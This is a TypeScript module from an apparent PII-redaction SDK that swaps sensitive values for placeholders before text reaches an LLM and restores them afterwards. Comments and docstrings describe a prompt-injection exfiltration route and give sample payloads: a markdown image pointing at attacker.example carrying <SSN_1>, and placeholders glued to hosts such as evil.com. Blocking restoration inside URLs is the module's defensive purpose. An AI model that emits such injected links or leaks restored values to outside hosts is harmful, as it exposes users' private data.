// Consistent placeholders for the LLM, and restore on the way back.
//
// Every sensitive value sent to the LLM is replaced by a typed, numbered,
// stable placeholder:
//
//   "234-12-1234"          -> <SSN_1>
//   "AKIAIOSFODNN7EXAMPLE" -> <AWS_KEY_1>
//   "bob@example.com"      -> <EMAIL_1>
//
// Within one map the same value always gets the same placeholder, so the
// model can still tell values apart. The model answers with placeholders and
// they are swapped back for the caller. The map lives in memory only.
//
// Port of taintward/sdk/placeholders.py (without the vault backend).

import type { Sensitivity } from "./detect/index.js";

/** <PERSON_1>, < PERSON_1 >, <person_1>, &lt;PERSON_1&gt; (HTML-escaped). */
export const PLACEHOLDER_SOURCE = String.raw`(?:<|&lt;)\s*([A-Za-z][A-Za-z0-9_]*?)_(\d{1,6})\s*(?:>|&gt;)`;
const PLACEHOLDER_G = new RegExp(PLACEHOLDER_SOURCE, "g");
const PLACEHOLDER_FULL = new RegExp(`^${PLACEHOLDER_SOURCE}$`);
const EXACT_FULL = new RegExp(`^${PLACEHOLDER_SOURCE}$`);
const PLACEHOLDER_ANY = new RegExp(PLACEHOLDER_SOURCE);

// Tolerant restore: forms real models write instead of <PERSON_1> (measured
// for the Python SDK, see docs/placeholders-eval.md):
//
//   bracketed  [PERSON_1] {PERSON_1} {{PERSON_1}} (PERSON_1) <Person 1>
//              <PERSON-1> \<PERSON\_1\> «PERSON_1» ＜PERSON_1＞ 【PERSON_1】
//   bare       PERSON_1, Person_1, PERSON\_1 (markdown escaped)
//
// A form is restored only when it names a placeholder that is in this map,
// so text like "[Step 1]" is never touched. The Python SDK also restores
// "Person 1" when that is unambiguous; this port does not.
const WORD = String.raw`[^\P{L}][\p{L}\p{N}]*`;
const SEP = String.raw`(?:\\?[_＿]|[ \-])`;
const OPEN = String.raw`\\?(?:<|&lt;|\{\{|\[\[|\[|\{|\(|«|‹|〈|《|＜|【|「|『)`;
const CLOSE = String.raw`\\?(?:>|&gt;|\}\}|\]\]|\]|\}|\)|»|›|〉|》|＞|】|」|』)`;
const TOLERANT_SOURCE =
  String.raw`(?<exact>(?:<|&lt;)\s*(?<elabel>[A-Za-z][A-Za-z0-9_]*?)_(?<enum>\d{1,6})\s*(?:>|&gt;))` +
  String.raw`|(?<open>${OPEN})[ \t]*(?<blabel>${WORD}(?:${SEP}${WORD})*?)${SEP}?(?<bnum>\d{1,6})[ \t]*${CLOSE}` +
  String.raw`|(?<![\p{L}\p{N}_\\])(?<ulabel>${WORD}(?:\\?[_＿]${WORD})*?)\\?[_＿](?<unum>\d{1,6})(?![\p{L}\p{N}_])`;
const TOLERANT_G = new RegExp(TOLERANT_SOURCE, "gu");
const TOLERANT_ANY = new RegExp(TOLERANT_SOURCE, "u");
/** A bare form glued to a word before or after it ("EXAMPLEPERSON_1", "PERSON_1ghp_..."), see reserve(). */
const GLUED_G = /(\p{L}[\p{L}_]{0,39})\\?[_＿](\d{1,6})/gu;
const GLUED_ANY = new RegExp(GLUED_G.source, "u");
/** <PERSON> with no number: the model dropped the number (never restored). */
const NUMBERLESS_G = /(?:<|&lt;|\[)\s*([A-Za-z][A-Za-z_]*)\s*(?:>|&gt;|\])/g;

/** Other names models use for a label, mostly from translating it. */
const ALIASES: Record<string, string> = {
  NAME: "PERSON", PERSONA: "PERSON", PERSONNE: "PERSON", PERSONE: "PERSON",
  PERSOON: "PERSON", NOMBRE: "PERSON", NOM: "PERSON",
  MAIL: "EMAIL", E_MAIL: "EMAIL", CORREO: "EMAIL", COURRIEL: "EMAIL",
  TELEFONO: "PHONE", TELEFON: "PHONE", TELEPHONE: "PHONE", TEL: "PHONE",
  SOZIALVERSICHERUNGSNUMMER: "SSN",
  TARJETA: "CARD", CARTE: "CARD", KARTE: "CARD", CREDIT_CARD: "CARD",
  名前: "PERSON", 氏名: "PERSON", 姓名: "PERSON", 名字: "PERSON", 人物: "PERSON",
  メールアドレス: "EMAIL", メール: "EMAIL", 电子邮件: "EMAIL", 邮箱: "EMAIL",
  電話番号: "PHONE", 电话: "PHONE", 电话号码: "PHONE",
};

/** Detector entity type -> short placeholder label. */
const LABELS: Record<string, string> = {
  PERSON: "PERSON",
  US_SSN: "SSN",
  USA_SSN: "SSN",
  EMAIL_ADDRESS: "EMAIL",
  PHONE_NUMBER: "PHONE",
  AWS_ACCESS_KEY: "AWS_KEY",
  GITHUB_TOKEN: "GITHUB_TOKEN",
  GENERIC_API_KEY: "API_KEY",
  CREDIT_CARD: "CARD",
  IBAN_CODE: "IBAN",
  IP_ADDRESS: "IP",
  US_BANK_NUMBER: "BANK_ACCOUNT",
  US_DRIVER_LICENSE: "DRIVER_LICENSE",
  US_PASSPORT: "PASSPORT",
  LOCATION: "LOCATION",
  DATE_TIME: "DATE",
  URL: "URL",
  ORGANIZATION: "ORG",
  IN_AADHAAR: "AADHAAR",
  IN_PAN: "PAN",
  OVERSIZE_VALUE: "TOO_LARGE",
  UNSCANNED_VALUE: "UNSCANNED",
};

// Labels that look like Taintward placeholders even when this map does not
// have them: an unknown <PHONE_1> is worth a warning, an unknown [Step 1] is not.
const VOCAB: ReadonlySet<string> = new Set([...Object.values(LABELS), ...Object.keys(ALIASES), "SECRET", "PII"]);

/** What a model answer holds besides exact placeholders (forms, never values). */
export interface RestoreReport {
  /** Rewritten forms that were still restored, e.g. [PERSON_1]. */
  repaired: string[];
  /** Forms that point at a known placeholder but are not safe to restore. */
  lost: string[];
  /** Placeholders that are not in the map, e.g. an invented <PERSON_3>. */
  unknown: string[];
  /** Known placeholders inside a link or image address, left as they are (gap G1). */
  blocked: string[];
}

type Kind = "exact" | "repaired" | "lost" | "unknown" | "blocked" | "ignore";

/** 'Aws key', 'AWS\\_KEY', full-width 'ＰＥＲＳＯＮ' -> 'AWS_KEY' / 'PERSON'. */
function normLabel(raw: string): string {
  return raw.normalize("NFKC").toUpperCase().replace(/[\s\-\\_]+/g, "_").replace(/^_+|_+$/g, "");
}

function isTitle(raw: string): boolean {
  return /^\p{Lu}[\p{Ll}\p{N}]*(?:[ _]\p{Lu}[\p{Ll}\p{N}]*)*$/u.test(raw);
}

// Known values shorter than this are not force-redacted by findKnown: a two
// letter value would match inside too many unrelated words.
const MIN_KNOWN_LEN = 3;

// Link and image addresses (gap G1 in docs/threat-model.md). A placeholder is
// inside one when the word it is part of starts a URL, or when it sits in a
// markdown link target or an HTML URL attribute that is still open on the
// same line (those may hold spaces). The same rules as the Python SDK.
const URL_START =
  /[a-z][a-z0-9+.-]*:\/\/|\bwww\.|(?<![a-z])(?:mailto|data):|(?:^|[=<("'\[])[/\\]{2}(?=[^\s/\\])/i;
const URL_ATTR = /\b(?:href|src|srcset|action|formaction|poster|background|cite|ping|data)\s*=\s*(["']?)/gi;
const REF_DEF = /^[ \t]{0,3}\[[^\]\n]+\]:[ \t]/;
const BLANK_LINE = /\n[ \t]*\n/g;
const URL_LOOKBACK = 2000;
// A bare host with a path or query in the word before ("attacker.example/<SSN_1>").
const BARE_HOST = /(?<![\p{L}\p{N}_@.-])(?:[a-z0-9](?:[a-z0-9-]*[a-z0-9])?\.)+[a-z]{2,63}\.?(?::\d{1,5})?[/?#]/iu;
// What may follow a placeholder that is part of a host name ("<SSN_1>.attacker.example").
const HOST_AFTER = /^[a-z0-9-]*[.@][a-z0-9]/i;
// A tail that may still become HOST_AFTER (a stream holds it back).
const HOST_AFTER_PARTIAL = /^[a-z0-9-]*[.@]?$/i;
// Longest host name: a placeholder followed by this much host text is held.
const HOST_HOLD = 256;

/**
 * Is position `pos` of `text` inside a link or image address? True when the
 * word starts a URL (a scheme, "www.", or a host written as "//host"), when
 * the word before holds a bare host and a path ("attacker.example/"), when
 * the line is a markdown reference definition, or when a markdown link target
 * or an HTML URL attribute is still open. Those may start on the next line,
 * so the check looks back over the paragraph, not only the line. `end` is
 * where the placeholder ends: glued to a host after it
 * ("<SSN_1>.attacker.example", "<SSN_1>@evil.com") the value would become
 * part of a host name, which a DNS lookup sends out.
 */
export function inUrl(text: string, pos: number, end?: number): boolean {
  if (end !== undefined && HOST_AFTER.test(text.slice(end, end + 300))) return true;
  const head = text.slice(Math.max(0, pos - URL_LOOKBACK), pos);
  const line = head.slice(head.lastIndexOf("\n") + 1);
  const word = line.slice(Math.max(line.lastIndexOf(" "), line.lastIndexOf("\t")) + 1);
  if (URL_START.test(word) || REF_DEF.test(line) || BARE_HOST.test(word)) return true;
  // The paragraph so far: a blank line ends a link target or an HTML tag.
  let para = head;
  for (const blank of head.matchAll(BLANK_LINE)) para = head.slice(blank.index! + blank[0].length);
  const i = para.lastIndexOf("](");
  if (i >= 0 && !para.slice(i + 2).includes(")")) return true;
  let attr: RegExpMatchArray | undefined;
  for (const m of para.matchAll(URL_ATTR)) attr = m;
  if (attr === undefined) return false;
  const rest = para.slice(attr.index! + attr[0].length);
  if (attr[1]) return !rest.includes(attr[1]);
  // No quote (src=//host/x): only inside an open tag, up to the next space.
  const tag = para.lastIndexOf("<", attr.index! - 1);
  return (
    tag >= 0 && /[a-z]/i.test(para.charAt(tag + 1)) && !para.slice(tag, attr.index!).includes(">") && !/[\s>]/.test(rest)
  );
}

/** Where the JSON string holding position `pos` starts (after its quote); 0 if none. */
function jsonStringStart(s: string, pos: number): number {
  let i = s.lastIndexOf('"', pos - 1);
  while (i >= 0) {
    let j = i;
    while (j > 0 && s[j - 1] === "\\") j--;
    if ((i - j) % 2 === 0) return i + 1; // not an escaped quote
    i = i > 0 ? s.lastIndexOf('"', i - 1) : -1;
  }
  return 0;
}

function restoreInUrlsDefault(): boolean {
  const env = (globalThis as { process?: { env?: Record<string, string | undefined> } }).process?.env;
  return ["1", "true", "yes", "on"].includes((env?.TAINTWARD_RESTORE_IN_URLS ?? "").trim().toLowerCase());
}

export interface PlaceholderMapOptions {
  /**
   * Also restore placeholders inside link and image addresses. Default false
   * (or TAINTWARD_RESTORE_IN_URLS=1): an injected
   * ![x](https://attacker.example/?d=<SSN_1>) keeps the placeholder (gap G1).
   */
  restoreInUrls?: boolean;
}

/** Placeholder label for a detector entity type, e.g. US_SSN -> SSN. */
export function labelFor(entityType: string | undefined, sensitivity: Sensitivity): string {
  if (entityType && LABELS[entityType]) return LABELS[entityType]!;
  if (entityType) {
    const safe = entityType.toUpperCase().replace(/[^A-Z0-9]+/g, "_").replace(/^_+|_+$/g, "");
    if (safe) return safe;
  }
  return sensitivity === "secret" ? "SECRET" : "PII";
}

/** A detection-shaped span for a value the map already knows. */
export interface KnownSpan {
  entityType: string;
  start: number;
  end: number;
  score: number;
  sensitivity: Sensitivity;
}

interface Entry {
  value: string;
  entityType: string;
  sensitivity: Sensitivity;
}

/** Is there an ASCII letter or digit at `i`? */
function isWordAt(text: string, i: number): boolean {
  const c = text.charCodeAt(i);
  return (c >= 48 && c <= 57) || (c >= 65 && c <= 90) || (c >= 97 && c <= 122);
}

function canonical(label: string, num: string): string {
  return `<${label.toUpperCase()}_${parseInt(num, 10)}>`;
}

/** Placeholder <-> real value map for one run (one conversation). */
export class PlaceholderMap {
  private byValue = new Map<string, string>();
  private byPlaceholder = new Map<string, Entry>();
  private counts = new Map<string, number>();
  // Placeholder names that were already in the input text: never given to a
  // value, so restore leaves them as they are. See reserve().
  private reserved = new Set<string>();
  // The first characters of the known values -> the lengths of the values that
  // start with them, longest first. See findKnown().
  private known = new Map<string, number[]>();
  private labels = new Set<string>(); // PERSON, SSN, ... of the placeholders so far
  readonly restoreInUrls: boolean;

  constructor(options: PlaceholderMapOptions = {}) {
    this.restoreInUrls = options.restoreInUrls ?? restoreInUrlsDefault();
  }

  /** The stable placeholder for `value`; a new one if it is unseen. */
  placeholderFor(value: string, entityType?: string, sensitivity: Sensitivity = "pii"): string {
    const have = this.byValue.get(value);
    if (have !== undefined) return have;
    const label = labelFor(entityType, sensitivity);
    let n = (this.counts.get(label) ?? 0) + 1;
    let ph = `<${label}_${n}>`;
    while (this.byPlaceholder.has(ph) || this.reserved.has(ph)) {
      n += 1;
      ph = `<${label}_${n}>`;
    }
    this.counts.set(label, n);
    this.byPlaceholder.set(ph, { value, entityType: entityType ?? "", sensitivity });
    this.byValue.set(value, ph);
    this.labels.add(label);
    if (value.length >= MIN_KNOWN_LEN) {
      const start = value.slice(0, MIN_KNOWN_LEN);
      const lengths = this.known.get(start) ?? [];
      if (!lengths.includes(value.length)) this.known.set(start, [...lengths, value.length].sort((a, b) => b - a));
    }
    return ph;
  }

  /**
   * Mark the placeholder names already written in `value` (input text, before
   * it is redacted) as taken. Without this, a text holding a literal <SSN_1>
   * next to a real SSN gave the SSN that same name, and restore turned both
   * into the SSN. A name the map already gave to a value is left as it is.
   */
  reserve(value: unknown): void {
    for (const s of stringsAndJson(value)) {
      for (const m of s.matchAll(TOLERANT_G)) {
        const g = m.groups ?? {};
        const label = g.elabel ?? g.blabel ?? g.ulabel;
        const num = g.enum ?? g.bnum ?? g.unum;
        if (label === undefined || num === undefined) continue;
        const ph = `<${normLabel(label)}_${parseInt(num, 10)}>`;
        if (!this.byPlaceholder.has(ph)) this.reserved.add(ph);
      }
      // "EXAMPLEPERSON_1", "PERSON_1ghp_...": a bare form glued to a word is
      // not one, but becomes one when that word is redacted. Reserve every
      // label the letters may end with, and every number the digits may
      // start with.
      for (const m of s.matchAll(GLUED_G)) {
        const run = m[1]!;
        const digits = m[2]!;
        for (let i = 0; i < run.length; i++) {
          const label = normLabel(run.slice(i));
          if (!label || !/^\p{L}/u.test(label)) continue;
          for (let k = 1; k <= digits.length; k++) {
            const ph = `<${label}_${parseInt(digits.slice(0, k), 10)}>`;
            if (!this.byPlaceholder.has(ph)) this.reserved.add(ph);
          }
        }
      }
    }
  }

  /** Real value for a placeholder (any spacing / case variant), or undefined. */
  lookup(placeholder: string): string | undefined {
    const m = PLACEHOLDER_FULL.exec(placeholder.trim());
    if (!m) return undefined;
    return this.byPlaceholder.get(canonical(m[1]!, m[2]!))?.value;
  }

  has(placeholder: string): boolean {
    return this.lookup(placeholder) !== undefined;
  }

  /**
   * Spans of values this map already knows, found by exact match. Used with
   * the detector so a known value is redacted even where the detector would
   * miss it in a new context. Whole words only, and the longest value where
   * several start. The time depends on the text, not on how many values are
   * known: this runs on every string of a payload while the map grows.
   */
  findKnown(text: string): KnownSpan[] {
    const out: KnownSpan[] = [];
    if (this.known.size === 0) return out;
    for (let i = 0; i + MIN_KNOWN_LEN <= text.length; i++) {
      if (i > 0 && isWordAt(text, i - 1)) continue; // inside a word
      const lengths = this.known.get(text.slice(i, i + MIN_KNOWN_LEN));
      for (const n of lengths ?? []) {
        const end = i + n;
        if (end > text.length || (end < text.length && isWordAt(text, end))) continue;
        const e = this.byPlaceholder.get(this.byValue.get(text.slice(i, end)) ?? "");
        if (!e) continue;
        out.push({ entityType: e.entityType, start: i, end, score: 1, sensitivity: e.sensitivity });
        i = end - 1;
        break;
      }
    }
    return out;
  }

  /**
   * Swap every known placeholder in `text` for its real value, including the
   * rewritten forms models write ([PERSON_1], PERSON_1). Unknown placeholders
   * stay as they are. A string that is a JSON object or array (tool call
   * arguments) is restored inside the parsed JSON, so a real value with a
   * quote or backslash stays valid JSON, and a "<" escaped as \\u003c (Ollama)
   * is still found. Placeholders inside a link or image address stay as they
   * are unless `restoreInUrls` (gap G1). `before` is text that came before
   * `text` (earlier stream chunks), used only to see whether a placeholder
   * continues a link address.
   */
  restoreText(text: string, before = ""): string {
    if (typeof text !== "string" || !text) return text;
    const first = text.trimStart()[0];
    if ((first === "{" || first === "[") && (text.includes("\\u003c") || TOLERANT_ANY.test(text))) {
      let parsed: unknown;
      try {
        parsed = JSON.parse(text);
      } catch {
        parsed = undefined;
      }
      if (parsed !== null && typeof parsed === "object") {
        const before = JSON.stringify(parsed);
        const after = JSON.stringify(this.restore(parsed));
        return after === before ? text : after;
      }
    }
    return this.replaceForms(text, (v) => v, before);
  }

  /**
   * Like restoreText, for text that sits inside a JSON string (a streamed
   * piece of tool call arguments): the real value is JSON-escaped.
   */
  restoreJsonFragment(text: string, before = ""): string {
    return this.replaceForms(text, (v) => JSON.stringify(v).slice(1, -1), before, true);
  }

  /** What restoring `text` (a model answer, before restore) will do. */
  diagnose(text: string): RestoreReport {
    const out: RestoreReport = { repaired: [], lost: [], unknown: [], blocked: [] };
    if (typeof text !== "string" || !text) return out;
    const first = text.trimStart()[0];
    if ((first === "{" || first === "[") && TOLERANT_ANY.test(text)) {
      let parsed: unknown;
      try {
        parsed = JSON.parse(text);
      } catch {
        parsed = undefined;
      }
      if (parsed !== null && typeof parsed === "object") {
        // tool call arguments: check each string, as restoreText does
        return mergeReports(stringsIn(parsed, 0).map((s) => this.diagnose(s)));
      }
    }
    for (const m of text.matchAll(TOLERANT_G)) {
      let [value, kind] = this.classify(m);
      if (value !== undefined && !this.restoreInUrls && inUrl(text, m.index!, m.index! + m[0].length)) kind = "blocked";
      if (kind === "repaired" || kind === "lost" || kind === "unknown" || kind === "blocked") {
        out[kind].push(m[0].trim());
      }
    }
    for (const m of text.matchAll(NUMBERLESS_G)) {
      if (this.labels.has(normLabel(m[1]!))) out.lost.push(m[0]);
    }
    return out;
  }

  private replaceForms(text: string, encode: (v: string) => string, before = "", inJson = false): string {
    if (typeof text !== "string" || !text || this.byPlaceholder.size === 0 || !TOLERANT_ANY.test(text)) return text;
    const tail = before.slice(-2000);
    return text.replace(TOLERANT_G, (...args) => {
      const groups = args[args.length - 1] as Record<string, string>;
      const offset = args[args.length - 3] as number;
      const m = args.slice(0, -3) as unknown as RegExpMatchArray;
      m.groups = groups;
      const [value] = this.classify(m);
      if (value === undefined) return m[0] as string;
      if (!this.restoreInUrls) {
        // In JSON, look only at the JSON string the placeholder is in.
        const full = tail + text;
        const pos = tail.length + offset;
        const start = inJson ? jsonStringStart(full, pos) : 0;
        if (inUrl(full.slice(start), pos - start, pos - start + (m[0] as string).length)) return m[0] as string;
      }
      const whole = m[0] as string;
      // "\<SSN_1>": the backslash was in the text before the value
      // ("C:\Users\<PERSON_1>"), not a markdown escape, which also escapes
      // the "_" or the ">". Keep it.
      if (groups.open?.startsWith("\\") && EXACT_FULL.test(whole.slice(1))) return "\\" + encode(value);
      return encode(value);
    });
  }

  private resolve(label: string, num: string): Entry | undefined {
    const n = parseInt(num, 10);
    let e = this.byPlaceholder.get(`<${label}_${n}>`);
    if (e === undefined && ALIASES[label] && !this.labels.has(label)) {
      e = this.byPlaceholder.get(`<${ALIASES[label]}_${n}>`);
    }
    return e;
  }

  private unknownKind(label: string): Kind {
    return this.labels.has(label) || VOCAB.has(label) ? "unknown" : "ignore";
  }

  /** [real value or undefined, kind] for one match of the tolerant pattern. */
  private classify(m: RegExpMatchArray): [string | undefined, Kind] {
    const g = m.groups ?? {};
    if (g.exact) {
      const e = this.byPlaceholder.get(canonical(g.elabel!, g.enum!));
      if (e) return [e.value, "exact"];
      const r = this.resolve(normLabel(g.elabel!), g.enum!);
      if (r) return [r.value, "repaired"];
      return [undefined, this.unknownKind(normLabel(g.elabel!))];
    }
    if (g.blabel) {
      const label = normLabel(g.blabel);
      const r = this.resolve(label, g.bnum!);
      if (r) return [r.value, "repaired"];
      return [undefined, this.unknownKind(label)];
    }
    const raw = (g.ulabel ?? "").replace(/\\/g, "");
    const label = normLabel(raw);
    const r = this.resolve(label, g.unum!);
    const letters = raw.replace(/[^A-Za-z]/g, "");
    if ((letters && letters === letters.toUpperCase()) || isTitle(raw)) {
      if (r) return [r.value, "repaired"];
      return [undefined, this.unknownKind(label)];
    }
    // person_1: could be a variable name in code; never restored.
    return [undefined, r ? "lost" : "ignore"];
  }

  /** Restore placeholders in a string / array / plain object (a new value). */
  restore<T>(value: T): T {
    return this.restoreAny(value, 0) as T;
  }

  private restoreAny(value: unknown, depth: number): unknown {
    if (depth > 64) return value;
    if (typeof value === "string") return this.restoreText(value);
    if (Array.isArray(value)) return value.map((v) => this.restoreAny(v, depth + 1));
    if (value !== null && typeof value === "object" && Object.getPrototypeOf(value) === Object.prototype) {
      const out: Record<string, unknown> = {};
      for (const [k, v] of Object.entries(value)) out[k] = this.restoreAny(v, depth + 1);
      return out;
    }
    return value;
  }

  /** The placeholders issued so far (never the values). */
  placeholders(): string[] {
    return [...this.byPlaceholder.keys()];
  }

  get size(): number {
    return this.byPlaceholder.size;
  }

  /** Drop the map. */
  clear(): void {
    this.byValue.clear();
    this.byPlaceholder.clear();
    this.counts.clear();
    this.reserved.clear();
    this.known.clear();
    this.labels.clear();
  }

  /** Never print values. */
  toString(): string {
    return `PlaceholderMap(${this.size} placeholders)`;
  }

  toJSON(): string {
    return this.toString();
  }

  [Symbol.for("nodejs.util.inspect.custom")](): string {
    return this.toString();
  }
}

/**
 * Buffers streamed text so a placeholder split across chunks is restored
 * whole. `push` returns the text that is safe to emit now; `flush` returns
 * the rest at the end of the stream.
 */
export class StreamRestorer {
  private pending = "";
  // Text already emitted (raw, last part only): tells whether a placeholder
  // in the next piece continues a link address (gap G1).
  private seen = "";

  constructor(
    private readonly map: PlaceholderMap,
    private readonly mode: "text" | "json" = "text",
    private readonly maxHold = 64,
  ) {}

  push(delta: string): string {
    this.pending += delta;
    const cut = holdFrom(this.pending, this.maxHold);
    const ready = this.pending.slice(0, cut);
    this.pending = this.pending.slice(cut);
    return this.apply(ready);
  }

  flush(): string {
    const rest = this.pending;
    this.pending = "";
    return this.apply(rest);
  }

  private apply(s: string): string {
    if (!s) return s;
    const before = this.seen;
    this.seen = (this.seen + s).slice(-2000);
    return this.mode === "json" ? this.map.restoreJsonFragment(s, before) : this.map.restoreText(s, before);
  }
}

// The start of a placeholder that is not finished yet: "<", "&lt", "<SSN",
// "<SSN_1", "[PERSON", "{{EMAIL_1" ...
const PARTIAL_ENTITY = /^&(?:l|lt|lt;?)?$/;
const PARTIAL = new RegExp(String.raw`^(?:${OPEN})?[ \t]*[\p{L}\p{N}_ \-\\＿]*(?:&|&g|&gt)?$`, "u");
// "{{PERSON_1}" or "[[PERSON_1]": the second closing bracket may still come.
const PARTIAL_DOUBLE = new RegExp(String.raw`^(?:\{\{|\[\[)[ \t]*[\p{L}\p{N}_ \-\\＿]*[}\]]$`, "u");
const OPENERS = new Set(["<", "&", "[", "{", "(", "\\", "«", "‹", "〈", "《", "＜", "【", "「", "『"]);

/** Index from which the text must be held back (text.length when none). */
function holdFrom(text: string, maxHold: number): number {
  const from = Math.max(0, text.length - maxHold);
  // A bare form (PERSON_1) can be cut anywhere: hold a trailing word run.
  let cut = text.length;
  while (cut > from && /[\p{L}\p{N}_＿\\]/u.test(text[cut - 1]!)) cut--;
  for (let i = from; i < cut; i++) {
    const c = text[i]!;
    if (!OPENERS.has(c)) continue;
    const rest = text.slice(i);
    if (PARTIAL_ENTITY.test(rest) || PARTIAL.test(rest) || PARTIAL_DOUBLE.test(rest)) {
      cut = i;
      break;
    }
  }
  return holdHost(text, cut);
}

/**
 * Do not emit a placeholder before the text after it shows whether it is part
 * of a host name ("<SSN_1>" then ".attacker.example"): hold from the last
 * placeholder when what follows it, up to `cut`, may still become one.
 */
function holdHost(text: string, cut: number): number {
  const from = Math.max(0, text.length - HOST_HOLD);
  let last: RegExpMatchArray | undefined;
  for (const m of text.slice(from, cut).matchAll(TOLERANT_G)) last = m;
  if (last === undefined) return cut;
  const start = from + last.index!;
  const end = start + last[0].length;
  return HOST_AFTER_PARTIAL.test(text.slice(end, cut)) ? start : cut;
}

// Short on purpose: it is added to every request that has placeholders. The
// same text as the Python SDK.
export const INSTRUCTION =
  "Some values in this conversation were replaced by placeholders: {names}. " +
  "Each one stands for a real value the user already gave, so it is not a blank " +
  "to fill in and it is safe to repeat. Copy each placeholder exactly as written, " +
  "with the angle brackets, wherever you need that value: in text, lists, JSON, " +
  "code and tool call arguments. Keep placeholders unchanged when you translate. " +
  "Do not invent new placeholders and do not ask for the real values.";
const INSTRUCTION_MAX = 20; // placeholders named in the instruction

/** The system line that asks the model to copy `names` exactly. */
export function instructionFor(names: readonly string[]): string {
  const shown = names.slice(0, INSTRUCTION_MAX);
  return INSTRUCTION.replace("{names}", shown.join(", ") + (names.length > shown.length ? ", ..." : ""));
}

/**
 * Strict mode: the model's answer has placeholders that could not be
 * restored. `lost` and `unknown` hold the placeholder forms (never values).
 */
export class PlaceholderRestoreError extends Error {
  constructor(
    readonly lost: string[],
    readonly unknown: string[],
  ) {
    super(`model answer has placeholders that could not be restored: ${[...lost, ...unknown].slice(0, 10).join(", ")}`);
    this.name = "PlaceholderRestoreError";
  }
}

/** Merge reports, keeping each form once. */
export function mergeReports(reports: readonly RestoreReport[]): RestoreReport {
  const keys = ["repaired", "lost", "unknown", "blocked"] as const;
  const out: RestoreReport = { repaired: [], lost: [], unknown: [], blocked: [] };
  for (const r of reports) for (const k of keys) out[k].push(...(r[k] ?? []));
  for (const k of keys) out[k] = [...new Set(out[k])];
  return out;
}

/**
 * Every string in `value` that may hold a placeholder form, and the strings
 * inside one that is a JSON document (tool call arguments): restore reads
 * those parsed, where "\\nPERSON_1" is a bare PERSON_1.
 */
function stringsAndJson(value: unknown): string[] {
  const out: string[] = [];
  for (const s of stringsIn(value, 0)) {
    if (!TOLERANT_ANY.test(s) && !GLUED_ANY.test(s) && !s.includes("\\")) continue;
    out.push(s);
    const first = s.trimStart()[0];
    if ((first === "{" || first === "[") && s.includes("\\")) {
      try {
        out.push(...stringsIn(JSON.parse(s), 0));
      } catch {
        // not JSON
      }
    }
  }
  return out;
}

function stringsIn(value: unknown, depth: number): string[] {
  if (depth > 64) return [];
  if (typeof value === "string") return [value];
  if (Array.isArray(value)) return value.flatMap((v) => stringsIn(v, depth + 1));
  if (value !== null && typeof value === "object") {
    return Object.values(value).flatMap((v) => stringsIn(v, depth + 1));
  }
  return [];
}
